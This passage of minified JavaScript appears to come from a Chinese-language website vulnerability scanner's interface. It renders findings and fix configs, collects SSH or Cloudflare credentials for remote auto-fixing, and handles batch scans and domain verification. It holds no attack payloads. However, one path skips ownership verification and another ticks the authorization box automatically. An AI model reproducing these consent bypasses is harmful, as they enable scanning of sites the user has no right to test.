style="cursor:pointer;font-size:13px;font-weight:600;padding:6px;background:var(--bg);border-radius:2px">详细问题列表（'+a.length+" 项）</summary>",f+='<div style="margin-top:6px;max-height:280px;overflow-y:auto">',a.forEach(function(y){let b=y.severity==="high"?"#c75450":y.severity==="medium"?"#f0a732":"#4b6eaf",k=y.severity==="high"?"高":y.severity==="medium"?"中":"低",x=y.fix||y.recommendation||"";f+='<div data-finding-name="'+w(y.name||"")+'" data-severity="'+(y.severity||"low")+'" data-owasp="'+w(y.owasp||"")+'" data-detail="'+w(y.detail||"")+'" data-fix="'+w(x)+'" style="padding:8px;margin-bottom:6px;border-left:3px solid '+b+';background:var(--bg);border-radius:2px">',f+='<div style="display:flex;align-items:center;justify-content:space-between;gap:6px"><div style="font-size:13px;font-weight:600">'+w(y.name||"")+"</div>",f+='<span style="font-size:11px;padding:2px 6px;border-radius:2px;background:'+b+';color:#fff">'+k+"</span>";let C={critical:"P0",high:"P1",medium:"P2",low:"P3"}[y.severity]||"P3",R={P0:"#c75450",P1:"#f0a732",P2:"#f0a732",P3:"#73c990"};f+='<span style="font-size:11px;padding:2px 6px;border-radius:2px;background:#2b2b2b;color:'+R[C]+";font-weight:600;margin-left:6px;border:1px solid "+R[C]+'">'+C+"</span></div>";let O=["sqli","xss","csrf","ssti","open_redirect","cmdi","traversal","deserialization","ssrf","xxe","idor","info_leak","auth_weakness","bruteforce_protection","unauthorized_access","api_auth_missing","sensitive_config_exposure","clickjacking","file_upload","logic_bypass"],j=String(y.type||"").toLowerCase();O.indexOf(j)>=0&&(f+='<div style="margin-top:4px"><span style="font-size:11px;padding:2px 8px;border-radius:2px;background:#2b2b2b;color:#c75450;font-weight:600;border:1px solid #c75450">代码层漏洞</span></div>'),y.owasp&&(f+='<div style="font-size:11px;color:#a5b4fc;margin-top:2px">OWASP: '+y.owasp+"</div>"),y.detail&&(f+='<div style="font-size:12px;color:var(--text-secondary);margin-top:4px">'+w(y.detail)+"</div>"),y.recommendation&&(f+='<div style="font-size:12px;color:#73c990;margin-top:4px">建议：'+w(y.recommendation)+"</div>"),x&&(f+='<details style="margin-top:6px"><summary style="cursor:pointer;font-size:12px;color:var(--primary);font-weight:600">建议</summary>',f+='<pre style="margin-top:4px;padding:8px;background:#0f172a;color:#a7f3d0;border-radius:2px;font-size:12px;line-height:1.4;overflow-x:auto;white-space:pre-wrap;word-break:break-all">'+w(x)+"</pre>",f+="</details>"),x&&(y&&y.verify_steps&&y.verify_steps.length>0?(f+='<details style="margin-top:6px"><summary style="cursor:pointer;font-size:12px;color:var(--success);font-weight:600">如何验证修复</summary>',f+='<div style="margin-top:6px;display:flex;flex-direction:column;gap:5px">',y.verify_steps.forEach(function(P,H){f+='<div style="font-size:11px;padding:5px 8px;background:#2b2b2b;border-radius:2px;border-left:2px solid #73c990">',f+='<div style="font-weight:600;color:var(--text-primary)">第'+(H+1)+"步："+w(P.method||"")+"</div>",P.expect&&(f+='<div style="color:var(--text-secondary);margin-top:2px">预期：'+w(P.expect)+"</div>"),f+="</div>"}),f+="</div></details>"):f+='<div style="margin-top:6px;font-size:12px;color:var(--primary)">验证方法：复测后重新扫描该网站，查看此项是否消失或评分是否提升。</div>'),f+='<div style="margin-top:4px;font-size:11px;color:var(--text-secondary)">说明：如认为此项需要复测，可结合建议、响应证据和二次扫描结果综合判断。</div>',f+="</div>"}),f+="</div></details>"),e&&e.fixes&&Object.keys(e.fixes).length>0){let y=e.fixes,b={nginx:"Nginx",apache:"Apache",express:"Express",flask:"Flask",spring_boot:"Spring Boot",cloudflare:"Cloudflare",python:"Python",nodejs:"Node.js"},x=["nginx","apache","express","flask","spring_boot","cloudflare","nodejs","python"].filter(function(z){return y[z]&&y[z].length>0});x.length>0&&(f+='<div style="margin-top:12px;padding:14px;border:1px solid #73c990;background:#2b2b2b;border-radius:2px">',f+='<div style="font-size:14px;font-weight:600;margin-bottom:8px;color:#73c990">完整建议（'+x.length+" 种平台）</div>",f+='<div style="display:flex;gap:4px;margin-bottom:10px;flex-wrap:wrap">',x.forEach(function(z,C){let R=C===0;f+=`<button onclick="switchPublicFixTab('`+z+`')" id="pub-fix-tab-`+z+'" style="padding:4px 10px;border-radius:2px;border:1px solid '+(R?"var(--success)":"var(--border)")+";background:"+(R?"var(--success)":"transparent")+";color:"+(R?"#fff":"var(--text-secondary)")+';cursor:pointer;font-size:12px">'+b[z]+"</button>"}),f+="</div>",x.forEach(function(z,C){let R=C===0?"block":"none",O=y[z];f+='<div id="pub-fix-pane-'+z+'" style="display:'+R+';max-height:240px;overflow-y:auto;background:#2b2b2b;color:#bbbbbb;padding:10px;border-radius:2px;font-size:12px;line-height:1.5;border:1px solid #555555">',O.forEach(function(j,P){let H=typeof j=="string"?j:j&&j.code?j.code:String(j);f+='<div style="margin-bottom:8px;padding-bottom:8px;border-bottom:1px dashed #555555">',f+='<div style="color:#808080;font-size:11px;margin-bottom:2px"># '+(P+1)+"</div>",f+='<pre style="margin:0;white-space:pre-wrap;word-break:break-all">'+w(H)+"</pre>",f+="</div>"}),f+="</div>"}),f+="</div>")}f+='<div style="margin-top:12px;display:flex;gap:8px;flex-wrap:wrap">',f+=`<button onclick="navigateTo('fixer')" style="background:var(--primary);color:#fff;border:none;padding:8px 14px;border-radius:2px;cursor:pointer;font-size:12px;font-weight:600">用修复器生成补丁</button>`,me()?f+='<button onclick="doPublicDemoFix()" style="background:var(--primary-dark,#4f46e5);color:#fff;border:none;padding:8px 14px;border-radius:2px;cursor:pointer;font-size:12px;font-weight:600">生成修复配置并预览</button>':f+=`<button onclick="navigateTo('profile')" style="background:var(--bg);color:var(--text);border:1px solid var(--border);padding:8px 14px;border-radius:2px;cursor:pointer;font-size:12px">登录后获取修复配置</button>`,f+="</div>",t.innerHTML=f}function ya(e){document.querySelectorAll('[id^="pub-fix-pane-"]').forEach(function(r){r.style.display="none"});let t=document.getElementById("pub-fix-pane-"+e);t&&(t.style.display="block"),document.querySelectorAll('[id^="pub-fix-tab-"]').forEach(function(r){r.style.background="transparent",r.style.color="var(--text-secondary)",r.style.border="1px solid var(--border)"});let i=document.getElementById("pub-fix-tab-"+e);i&&(i.style.background="var(--success)",i.style.color="#fff",i.style.border="1px solid var(--success)")}async function xa(){let e=document.getElementById("public-report-content");if(!e)return;let t=[];if(e.querySelectorAll("[data-finding-name]").forEach(function(i){t.push({name:i.getAttribute("data-finding-name"),severity:i.getAttribute("data-severity")||"low",owasp:i.getAttribute("data-owasp")||"",detail:i.getAttribute("data-detail")||"",fix:i.getAttribute("data-fix")||""})}),t.length===0){I("没有发现需要修复的问题");return}try{if(!(me()&&window._lastScanId)){if(me()){let i=document.getElementById("public-report-host")?document.getElementById("public-report-host").value:"https://example.com",r=await pe("/api/scan",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({url:i,depth:"standard",authorized:!!(document.getElementById("auth-check-step1")&&document.getElementById("auth-check-step1").checked||document.getElementById("auth-check")&&document.getElementById("auth-check").checked)})});if(r.ok){let s=await r.json();window._lastScanId=s.scan_id}}}}catch{}try{let i={findings:t};window._lastScanId&&(i.scan_id=window._lastScanId);let r=await pe("/api/simulate-fix",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify(i)}),s=await r.json();if(!r.ok){I("生成修复配置失败");return}rr(s)}catch(i){I("网络错误："+(i.message||i))}}function rr(e){try{let t=document.getElementById("public-report-content");if(!t)return;if(!e||typeof e!="object"){t.innerHTML='<div class="card"><p style="color:var(--danger)">修复对比数据无效</p></div>';return}let i="";i+='<div style="display:flex;align-items:center;justify-content:space-between;margin-top:8px">',i+='<h3 style="margin:0;font-size:16px">修复效果预览</h3>',i+='<button onclick="loadPublicDemo()" style="background:none;border:1px solid var(--border);color:var(--text);padding:5px 12px;border-radius:2px;cursor:pointer;font-size:12px">← 返回报告</button>',i+="</div>",i+='<div style="background:#3c3f41,rgba(75,110,175,0.08));border:1px solid rgba(16,185,129,0.3);border-radius:2px;padding:14px;margin-top:12px">',i+='<div style="font-size:14px;font-weight:600;color:#73c990">'+e.summary+"</div>",i+="</div>",i+='<div style="display:grid;grid-template-columns:1fr auto 1fr;gap:12px;align-items:center;margin-top:14px">',i+='<div style="text-align:center;background:var(--bg);border:1px solid var(--border);border-radius:2px;padding:14px">',i+='<div style="font-size:12px;color:var(--text-secondary)">复测前</div>',i+='<div style="font-size:36px;font-weight:700;color:#c75450;margin-top:4px">'+e.before_score+"</div>",i+="</div>",i+='<div style="text-align:center;color:#73c990;font-size:24px;font-weight:700">→</div>',i+='<div style="text-align:center;background:rgba(16,185,129,0.08);border:2px solid #73c990;border-radius:2px;padding:14px">',i+='<div style="font-size:12px;color:#73c990">复测后</div>',i+='<div style="font-size:36px;font-weight:700;color:#73c990;margin-top:4px">'+e.after_score+"</div>",i+='<div style="font-size:12px;color:#73c990;margin-top:2px">+ '+e.delta+" 分</div>",i+="</div>",i+="</div>",i+='<h4 style="font-size:14px;margin:14px 0 8px">修复项清单（'+e.fixed_count+" 项）</h4>",i+='<div style="max-height:300px;overflow-y:auto">',e.fixed_items.forEach(function(r,s){let a=r.severity==="high"?"#c75450":r.severity==="medium"?"#f0a732":"#4b6eaf",o=r.severity==="high"?"高":r.severity==="medium"?"中":"低";i+='<div style="display:flex;align-items:flex-start;gap:8px;padding:8px;margin-bottom:6px;background:var(--bg);border-radius:2px;border-left:3px solid '+a+'">',i+='<div style="font-size:14px;font-weight:600;color:#73c990;min-width:24px">'+(s+1)+".</div>",i+='<div style="flex:1"><div style="display:flex;align-items:center;gap:6px"><span style="font-size:12px;font-weight:600">'+w(r.name||"")+"</span>",i+='<span style="font-size:11px;padding:1px 5px;border-radius:2px;background:'+a+';color:#fff">'+o+"</span>",r.owasp&&(i+='<span style="font-size:11px;color:#a5b4fc">'+w(r.owasp)+"</span>"),i+="</div>",r.fix&&(i+='<div style="font-size:12px;color:var(--text-secondary);margin-top:4px;font-family:monospace;background:#0f172a;color:#e2e8f0;padding:6px;border-radius:2px;overflow-x:auto;white-space:pre">'+w(r.fix).substring(0,200)+"</div>"),i+="</div></div>"}),i+="</div>",i+='<div style="margin-top:12px;display:flex;gap:8px;flex-wrap:wrap">',me()?(i+=`<button onclick="navigateTo('fixer')" style="background:var(--primary);color:#fff;border:none;padding:8px 14px;border-radius:2px;cursor:pointer;font-size:12px;font-weight:600">进入修复器获取完整补丁</button>`,i+=`<button onclick="showAutoFixDialog('`+(window._lastScanId||"")+"', "+(e.fixed_count||0)+')" style="background:#73c990;color:#fff;border:none;padding:8px 14px;border-radius:2px;cursor:pointer;font-size:12px;font-weight:600">应用修复</button>'):i+=`<button onclick="navigateTo('profile')" style="background:var(--primary);color:#fff;border:none;padding:8px 14px;border-radius:2px;cursor:pointer;font-size:12px;font-weight:600">登录后获取完整补丁代码</button>`,i+="</div>",t.innerHTML=i}catch(t){console.error("renderFixComparison error:",t);let i=document.getElementById("public-report-content");i&&(i.innerHTML='<div class="card"><p style="color:var(--danger)">渲染修复对比失败: '+w(t.message||String(t))+"</p></div>")}}function wa(e,t){try{if(document.getElementById("auto-fix-dialog"))return;if(!e){I("请先完成一次扫描");return}let i="";i+='<div style="position:fixed;top:0;left:0;right:0;bottom:0;background:rgba(0,0,0,0.6);z-index:9999;display:flex;align-items:center;justify-content:center;padding:20px" onclick="if(event.target===this)closeAutoFixDialog()">',i+='<div style="background:var(--surface);border-radius:2px;max-width:540px;width:100%;padding:22px;box-shadow:0 20px 60px rgba(0,0,0,0.4)">',i+='<div style="display:flex;align-items:center;justify-content:space-between;margin-bottom:14px">',i+='<h3 style="margin:0;font-size:18px">生成修复配置 '+t+" 项问题</h3>",i+='<button onclick="closeAutoFixDialog()" style="background:none;border:none;font-size:22px;cursor:pointer;color:var(--text-secondary)">×</button>',i+="</div>",i+='<div style="background:rgba(75,110,175,0.08);border:1px solid rgba(75,110,175,0.3);border-radius:2px;padding:12px;margin-bottom:16px;font-size:12px;color:var(--text-secondary)">',i+="<b>安全说明</b>：凭证仅在本请求中使用，不保存到数据库。<br>",i+="<b>修复流程</b>：连接 → 备份 → 写配置 → nginx -t 测试 → reload → 验证头<br>",i+="<b>失败回滚</b>：如 nginx -t 失败，自动停止不会 reload<br>",i+="<b>零停机</b>：用 reload 而非 restart",i+="</div>",i+='<div style="margin-bottom:14px">',i+='<label style="font-size:13px;font-weight:600;display:block;margin-bottom:8px">修复方式</label>',i+='<div style="display:grid;grid-template-columns:1fr 1fr;gap:8px">',i+='<label style="background:var(--bg);border:2px solid var(--primary);border-radius:2px;padding:10px;cursor:pointer;text-align:center" id="opt-ssh">',i+='<input type="radio" name="auto-fix-method" value="ssh" checked style="display:none">',i+='<div style="font-size:20px;color:var(--text-secondary)">SSH</div>',i+='<div style="font-size:12px;font-weight:600;margin-top:4px">SSH 登录服务器</div>',i+='<div style="font-size:11px;color:var(--text-secondary)">需服务器 SSH 账号</div>',i+="</label>",i+='<label style="background:var(--bg);border:2px solid var(--border);border-radius:2px;padding:10px;cursor:pointer;text-align:center" id="opt-cf">',i+='<input type="radio" name="auto-fix-method" value="cloudflare" style="display:none">',i+='<div style="font-size:20px;color:var(--text-secondary)">CF</div>',i+='<div style="font-size:12px;font-weight:600;margin-top:4px">Cloudflare API</div>',i+='<div style="font-size:11px;color:var(--text-secondary)">只需 API 令牌</div>',i+="</label>",i+="</div>",i+="</div>",i+='<div id="ssh-form">',i+='<div style="display:grid;grid-template-columns:1fr 1fr;gap:8px;margin-bottom:8px">',i+='<div><label style="font-size:12px;color:var(--text-secondary)">服务器 IP/域名</label><input id="af-host" type="text" placeholder="192.168.1.100" style="width:100%;padding:8px;border:1px solid var(--border);border-radius:2px;background:var(--bg);color:var(--text);font-size:12px"></div>',i+='<div><label style="font-size:12px;color:var(--text-secondary)">SSH 端口</label><input id="af-port" type="number" value="22" style="width:100%;padding:8px;border:1px solid var(--border);border-radius:2px;background:var(--bg);color:var(--text);font-size:12px"></div>',i+="</div>",i+='<div style="display:grid;grid-template-columns:1fr 1fr;gap:8px;margin-bottom:8px">',i+='<div><label style="font-size:12px;color:var(--text-secondary)">SSH 用户名</label><input id="af-user" type="text" value="root" style="width:100%;padding:8px;border:1px solid var(--border);border-radius:2px;background:var(--bg);color:var(--text);font-size:12px"></div>',i+='<div><label style="font-size:12px;color:var(--text-secondary)">平台</label><select id="af-platform" style="width:100%;padding:8px;border:1px solid var(--border);border-radius:2px;background:var(--bg);color:var(--text);font-size:12px"><option value="nginx">Nginx</option><option value="apache">Apache</option></select></div>',i+="</div>",i+='<div style="margin-bottom:12px"><label style="font-size:12px;color:var(--text-secondary)">SSH 密码 <span style="color:#c75450">*（仅本次使用，不保存）</span></label><input id="af-pass" type="password" placeholder="••••••" style="width:100%;padding:8px;border:1px solid var(--border);border-radius:2px;background:var(--bg);color:var(--text);font-size:12px"></div>',i+="</div>",i+='<div id="cf-form" style="display:none">',i+='<div style="margin-bottom:8px"><label style="font-size:12px;color:var(--text-secondary)">Cloudflare API 令牌</label><input id="af-cf-token" type="password" placeholder="Cloudflare 令牌" style="width:100%;padding:8px;border:1px solid var(--border);border-radius:2px;background:var(--bg);color:var(--text);font-size:12px"></div>',i+='<div style="margin-bottom:12px"><label style="font-size:12px;color:var(--text-secondary)">Zone（域名，如 example.com）</label><input id="af-cf-zone" type="text" placeholder="示例.com" style="width:100%;padding:8px;border:1px solid var(--border);border-radius:2px;background:var(--bg);color:var(--text);font-size:12px"></div>',i+="</div>",i+='<label style="display:flex;gap:8px;align-items:center;margin-top:10px;font-size:12px;color:var(--text-secondary)"><input id="af-apply" type="checkbox"> 我已审核补丁，允许远程写入并重载服务</label>',i+=`<button onclick="executeAutoFix('`+e+`')" style="width:100%;background:#73c990;color:#fff;border:none;padding:12px;border-radius:2px;cursor:pointer;font-size:14px;font-weight:600;margin-top:8px">生成修复配置 / 执行已审核变更</button>`,i+='<div id="af-result" style="margin-top:14px"></div>',i+="</div></div>";let r=document.createElement("div");r.id="auto-fix-dialog",r.innerHTML=i,document.body.appendChild(r),setTimeout(function(){document.querySelectorAll('input[name="auto-fix-method"]').forEach(function(a){a.addEventListener("change",function(){let o=document.getElementById("ssh-form"),n=document.getElementById("cf-form"),l=document.getElementById("opt-ssh"),u=document.getElementById("opt-cf");this.value==="ssh"?(o.style.display="block",n.style.display="none",l.style.borderColor="var(--primary)",u.style.borderColor="var(--border)"):(o.style.display="none",n.style.display="block",l.style.borderColor="var(--border)",u.style.borderColor="var(--primary)")})})},50)}catch(i){console.error("showAutoFixDialog error:",i),I("打开修复配置对话框失败: "+(i.message||String(i)),"error")}}function ka(){let e=document.getElementById("auto-fix-dialog");e&&e.remove()}async function _a(e){let t=document.querySelector('input[name="auto-fix-method"]:checked');if(!t){I("请选择修复方式","error");return}let i=t.value,r=document.getElementById("af-result");if(r){r.innerHTML='<div style="background:var(--bg);border-radius:2px;padding:12px;font-size:12px;color:var(--text-secondary)">正在连接服务器并执行修复，请稍候...</div>';try{let s={scan_id:e,apply:!!(document.getElementById("af-apply")&&document.getElementById("af-apply").checked)};if(i==="ssh"){if(s.credentials={host:document.getElementById("af-host").value.trim(),port:parseInt(document.getElementById("af-port").value)||22,username:document.getElementById("af-user").value.trim()||"root",password:document.getElementById("af-pass").value,platform:document.getElementById("af-platform").value},!s.credentials.host||!s.credentials.password){r.innerHTML='<div style="background:#3c3f41;border:1px solid #c75450;border-radius:2px;padding:12px;font-size:12px;color:#c75450">错误：请填写服务器 IP 和密码</div>';return}}else if(s.cf_token=document.getElementById("af-cf-token").value.trim(),s.cf_zone=document.getElementById("af-cf-zone").value.trim(),!s.cf_token||!s.cf_zone){r.innerHTML='<div style="background:#3c3f41;border:1px solid #c75450;border-radius:2px;padding:12px;font-size:12px;color:#c75450">错误：请填写 CF 令牌 和 Zone</div>';return}let o=await pe(i==="ssh"?"/api/auto-fix":"/api/auto-fix-via-cloudflare",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify(s)}),n=await o.json();if(!o.ok||!n.success){r.innerHTML='<div style="background:#3c3f41;border:1px solid #c75450;border-radius:2px;padding:12px;font-size:12px"><b>修复失败</b><br><pre style="margin:6px 0 0;font-size:12px;white-space:pre-wrap">'+w(JSON.stringify(n,null,2))+"</pre></div>";return}let l='<div style="background:rgba(16,185,129,0.1);border:1px solid #73c990;border-radius:2px;padding:12px">';l+='<div style="font-size:14px;font-weight:600;color:#73c990;margin-bottom:8px">'+(n.dry_run?"修复配置已生成（未写入服务器）":"修复成功")+"</div>",n.next_step&&(l+='<div style="font-size:12px;color:var(--text-secondary);margin-bottom:8px">'+w(n.next_step)+"</div>"),n.patch&&(l+='<pre style="max-height:220px;overflow:auto;background:#0f172a;color:#d1d5db;padding:8px;font-size:11px;white-space:pre-wrap">'+w(n.patch)+"</pre>"),n.host&&(l+='<div style="font-size:12px;color:var(--text-secondary)">服务器: '+w(n.host)+"</div>"),n.config_path&&(l+='<div style="font-size:12px;color:var(--text-secondary)">配置: '+w(n.config_path)+" ("+n.patch_size_bytes+" 字节)</div>"),n.config_test_ok!==void 0&&(l+='<div style="font-size:12px;color:'+(n.config_test_ok?"#73c990":"#c75450")+'">nginx -t: '+(n.config_test_ok?"配置合法":"配置错误，已停止 reload")+"</div>"),n.verified_headers&&n.verified_headers.length>0&&(l+='<div style="font-size:12px;font-weight:600;margin-top:8px">已验证的安全头：</div>',n.verified_headers.slice(0,6).forEach(function(u){l+='<div style="font-size:11px;font-family:monospace;background:#0f172a;color:#73c990;padding:4px;border-radius:3px;margin-top:2px">'+w(u)+"</div>"})),n.applied!==void 0&&(l+='<div style="font-size:12px;margin-top:8px">Cloudflare: '+n.applied+"/"+n.total+" 头已应用</div>"),l+='<button onclick="closeAutoFixDialog();loadHistory&&loadHistory()" style="width:100%;margin-top:10px;background:var(--primary);color:#fff;border:none;padding:8px;border-radius:2px;cursor:pointer;font-size:12px">完成</button>',l+="</div>",r.innerHTML=l,I("修复配置已应用。已验证 "+(n.verified_headers?n.verified_headers.length:0)+" 个安全头")}catch(s){r.innerHTML='<div style="background:#3c3f41;border:1px solid #c75450;border-radius:2px;padding:12px;font-size:12px">错误：网络错误: '+w(s.message||String(s))+"</div>"}}}function Sa(){if(!me()&&!isPublicDemoTarget(url)){I("请先登录"),Be("profile");return}let e=document.getElementById("batch-scan-modal");e&&(e.style.display="flex");let t=document.getElementById("batch-results");t&&(t.innerHTML="")}function Ea(){let e=document.getElementById("batch-scan-modal");e&&(e.style.display="none")}async function Ca(){let e=(document.getElementById("batch-urls").value||"").trim();if(!e){I("请输入至少 1 个 URL");return}let t=e.split(/\r?\n/).map(function(n){return n.trim()}).filter(Boolean);if(t.length>5){I("最多 5 个 URL");return}let i=document.getElementById("batch-auth-check");if(!i||!i.checked){I("请确认你拥有该域名或已获得授权。未经授权的安全扫描可能违反法律法规。");return}let r=document.getElementById("batch-deep"),s=r?r.checked:!1,a=document.getElementById("batch-go-btn");a&&(a.disabled=!0,a.textContent="扫描中…");let o=document.getElementById("batch-results");if(!o){a&&(a.disabled=!1,a.textContent="开始批量扫描");return}o.innerHTML='<div style="text-align:center;padding:20px;color:var(--text-secondary);font-size:13px">正在扫描 '+t.length+" 个目标…</div>";try{let n=await pe("/api/batch-scan",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({urls:t,deep:s,authorized:!!(i&&i.checked)})}),l=await n.json();if(!n.ok){o.innerHTML='<div style="color:#c75450;padding:10px">错误：'+w(kt(Je(l)))+"</div>";return}let u='<div style="font-size:13px;font-weight:600;margin-bottom:8px">扫描完成 · '+l.count+" 个目标</div>";l.results.forEach(function(v,d){let p=v.ok?v.score>=80?"#73c990":v.score>=50?"#f0a732":"#c75450":"#808080",h=v.ok?v.score>=80?"rgba(16,185,129,0.1)":v.score>=50?"rgba(240,167,50,0.1)":"rgba(199,84,80,0.1)":"rgba(156,163,175,0.1)";u+='<div style="background:'+h+';border-radius:2px;padding:10px;margin-bottom:8px;display:flex;align-items:center;justify-content:space-between;gap:10px">',u+='<div style="flex:1;min-width:0">',u+='<div style="font-size:12px;color:var(--text-secondary);overflow:hidden;text-overflow:ellipsis;white-space:nowrap">'+(d+1)+". "+v.url+"</div>",v.ok?u+='<div style="font-size:12px;color:var(--text-secondary);margin-top:3px">高 '+v.high+" · 中 "+v.medium+" · 低 "+v.low+"</div>":u+='<div style="font-size:12px;color:#c75450;margin-top:3px">错误：'+(v.error||"失败")+"</div>",u+="</div>",v.ok?u+='<div style="font-size:20px;font-weight:700;color:'+p+'">'+v.score+"</div>":u+='<div style="font-size:12px;color:#808080">无评分</div>',u+="</div>"}),o.innerHTML=u,I("批量体检完成")}catch(n){o.innerHTML='<div style="color:#c75450;padding:10px">网络错误：'+(n.message||n)+"</div>"}finally{a&&(a.disabled=!1,a.textContent="开始批量体检")}}function Gi(e){try{let t=document.getElementById("scan-url"),i=t?t.value.trim():"";if(!i){I("请输入目标网址");return}let r=document.getElementById("auth-check-step1");if(!r||!r.checked){I("请确认你拥有该域名或已获得授权。未经授权的安全扫描可能违反法律法规。");return}try{let o=new Date().toISOString();localStorage.setItem("vs_auth_checked_at",o),me()&&pe("/api/scan-auth-log",{method:"POST",body:JSON.stringify({authorized_at:o})}).catch(function(){})}catch{}if(/^https?:\/\//i.test(i)||(i="https://"+i,t&&(t.value=i)),!me()){I("请先登录"),Be("profile");return}let s=document.getElementById("auth-check");if(r&&s&&r.checked){s.checked=!0;let o=document.getElementById("scan-btn");o&&(o.disabled=!1)}let a=document.getElementById("scan-url-confirmed");a&&(a.value=i),Lt(),Ji()}catch(t){console.error("startScanDirect error:",t),ke=!1,fe("scan-btn",!1),fe("scan-btn-step1",!1),I("启动失败："+(t.message||String(t)))}}function wt(){let e=document.getElementById("scan-url"),i=!!(e?e.value.trim():""),r=document.getElementById("auth-check-step1"),s=document.getElementById("auth-check"),a=document.getElementById("scan-btn-step1"),o=document.getElementById("scan-btn"),n=i&&me(),l=i&&!!(s&&s.checked);a&&(a.disabled=!n),o&&(o.disabled=!l),r&&r.checked&&a&&a.disabled&&(a.disabled=!1)}function Lt(){try{wt()}catch{}setTimeout(function(){try{wt()}catch{}},100),setTimeout(function(){try{wt()}catch{}},500)}function za(e){let t=document.getElementById(e);if(!t)return;let i=t.value,r=document.getElementById(e+"-btn"),s=r?r.textContent:"",a=function(){r&&(r.textContent="已复制",r.style.background="rgba(115,201,144,0.2)",r.style.color="#16a34a",r.style.borderColor="rgba(115,201,144,0.4)",setTimeout(function(){r.textContent=s,r.style.background="rgba(75,110,175,0.1)",r.style.color="#4f46e5",r.style.borderColor="rgba(75,110,175,0.3)"},1500))};if(navigator.clipboard&&window.isSecureContext)navigator.clipboard.writeText(i).then(a).catch(function(){t.select(),document.execCommand("copy"),a()});else{t.select();try{document.execCommand("copy"),a()}catch{I("复制失败，请手动选择")}}}function Ta(e){try{if(!me()){I("请先登录后再使用"),Be("profile");return}let t=document.getElementById("scan-url");t&&(t.value=e);let i=document.getElementById("auth-check-step1");i&&!i.checked&&(i.checked=!0,i.dispatchEvent(new Event("change")));try{let r=new Date().toISOString();localStorage.setItem("vs_auth_checked_at",r),pe("/api/scan-auth-log",{method:"POST",body:JSON.stringify({authorized_at:r})}).catch(function(){})}catch{}Gi()}catch(t){console.error("quickDemo error:",t),I("启动未完成："+(t.message||String(t)),"error")}}function Ia(){window._publicReportResult&&Ht(window._publicReportResult)}function La(){let e=document.getElementById("scan-url"),t=e?e.value.trim():"";if(!t){I("请输入目标网址");return}/^https?:\/\//i.test(t)||(t="https://"+t,e&&(e.value=t));try{let v=new URL(t).hostname.toLowerCase();if(!v){I("网址格式不正确，请输入完整域名（如 example.com）");return}let d=/^(\d{1,3}\.){3}\d{1,3}$/.test(v)||v.indexOf(":")>=0,p=v==="localhost",h=v.indexOf(".")>=0;if(!d&&!p&&!h){I("网址格式不正确，请输入完整域名（如 example.com）或 IP 地址");return}}catch{I("网址格式不正确，请输入有效的 URL");return}Ot="vs-"+Math.random().toString(36).substring(2,10)+"-"+Date.now().toString(36);let i=ut(t),r=document.getElementById("verify-token"),s=document.getElementById("dns-record"),a=document.getElementById("verify-step-1"),o=document.getElementById("verify-step-2"),n=document.getElementById("verify-method-info"),l=document.getElementById("verify-confirm-btn");r&&(r.textContent=Ot),s&&(s.textContent="_vuln-sentinel."+i+' TXT "'+Ot+'"'),a&&(a.style.display="none"),o&&(o.style.display="block"),di="",n&&(n.innerHTML="<p>请选择一种验证方式</p>"),l&&(l.disabled=!0)}function Ba(e,t){di=t,document.querySelectorAll(".verify-method").forEach(function(s){s.classList.remove("selected")}),e&&e.classList.add("selected");let i=document.getElementById("verify-method-info");i&&(t==="dns"?i.innerHTML="<p>已选择 DNS TXT 验证。请在域名 DNS 管理中添加 TXT 记录后点击确认。</p>":i.innerHTML="<p>已选择网站文件验证。请在网站根目录创建验证文件后点击确认。</p>");let r=document.getElementById("verify-confirm-btn");r&&(r.disabled=!1)}function Aa(){if(!me()){I("请先登录"),Be("profile");return}let e=document.getElementById("scan-url"),t=e?e.value.trim():"";if(!t){I("请输入目标网址");return}if(/^https?:\/\//i.test(t)||(t="https://"+t,e&&(e.value=t)),!confirm(`跳过域名归属验证将直接进入扫描阶段。该选项仅适用于您已确认拥有该目标网站或正在测试环境使用的场景。

继续吗？`))return;let i=document.getElementById("scan-url-confirmed");i&&(i.value=t);let r=document.getElementById("auth-check");r&&(r.checked=!0),wt();let s=document.getElementById("verify-step-2"),a=document.getElementById("verify-step-3");s&&(s.style.display="none"),a&&(a.style.display="block"),I("已跳过验证，进入快速扫描")}function Oa(){if(!di){I("请先选择验证方式");return}if(!me()){I("请先登录"),Be("profile");return}let e=document.getElementById("verify-confirm-btn"),t=document.getElementById("scan-url"),i=t?t.value.trim():"";if(!i&&urlOverride&&(i=String(urlOverride).trim(),t&&(t.value=i)),!i){I("请输入目标网址");return}/^https?:\/\//i.test(i)||(i="https://"+i,t&&(t.value=i)),e&&(e.disabled=!0,e.textContent="正在查询 DNS / 下载验证文件..."),pe("/api/verify",{method:"POST",body:JSON.stringify({url:i,token:Ot,method:di})}).then(function(r){return r.json()}).then(function(r){if(e&&(e.disabled=!1,e.textContent="我已添加验证信息，确认验证"),r.success){let s=document.getElementById("scan-url-confirmed");s&&(s.value=i);let a=document.getElementById("auth-check");a&&(a.checked=!0);try{wt()}catch{}let o=document.getElementById("verify-step-2"),n=document.getElementById("verify-step-3");o&&(o.style.display="none"),n&&(n.style.display="block"),I("验证通过："+(r.message||""))}else{I("验证失败："+(r.message||"未找到验证信息"),"error");let s=document.getElementById("verify-method-info");s&&(s.innerHTML='<p style="color:var(--danger)">'+w(r.message||"验证失败")+"</p>")}}).catch(function(r){e&&(e.disabled=!1,e.textContent="我已添加验证信息，确认验证"),I("验证请求失败："+r.message,"error")})}function Ma(){Ft(Ot),I("令牌 已复制")}function Ra(e,t,i){let r=100;return e.forEach(function(s){s.level==="高风险"?r-=18:s.level==="中风险"?r-=10:s.level==="低风险"&&(r-=4)}),t&&(r+=12),i&&(r+=10),Math.max(10,Math.min(98,r))}function Ji(){try{if(ke){I("扫描进行中，请稍候");return}if(!me()&&!isPublicDemoTarget(s)){I("请先登录后再使用扫描功能"),Be("profile");return}ke=!0,fe("scan-btn",!0),fe("scan-btn-step1",!0);let e=document.getElementById("auth-check"),t=document.getElementById("auth-check-step1"),i=e&&e.checked||t&&t.checked||!1;if(!i){ke=!1,fe("scan-btn",!1),fe("scan-btn-step1",!1),I("请确认你拥有该域名或已获得授权。未经授权的安全扫描可能违反法律法规。");return}e&&!e.checked&&(e.checked=!0);try{let d=new 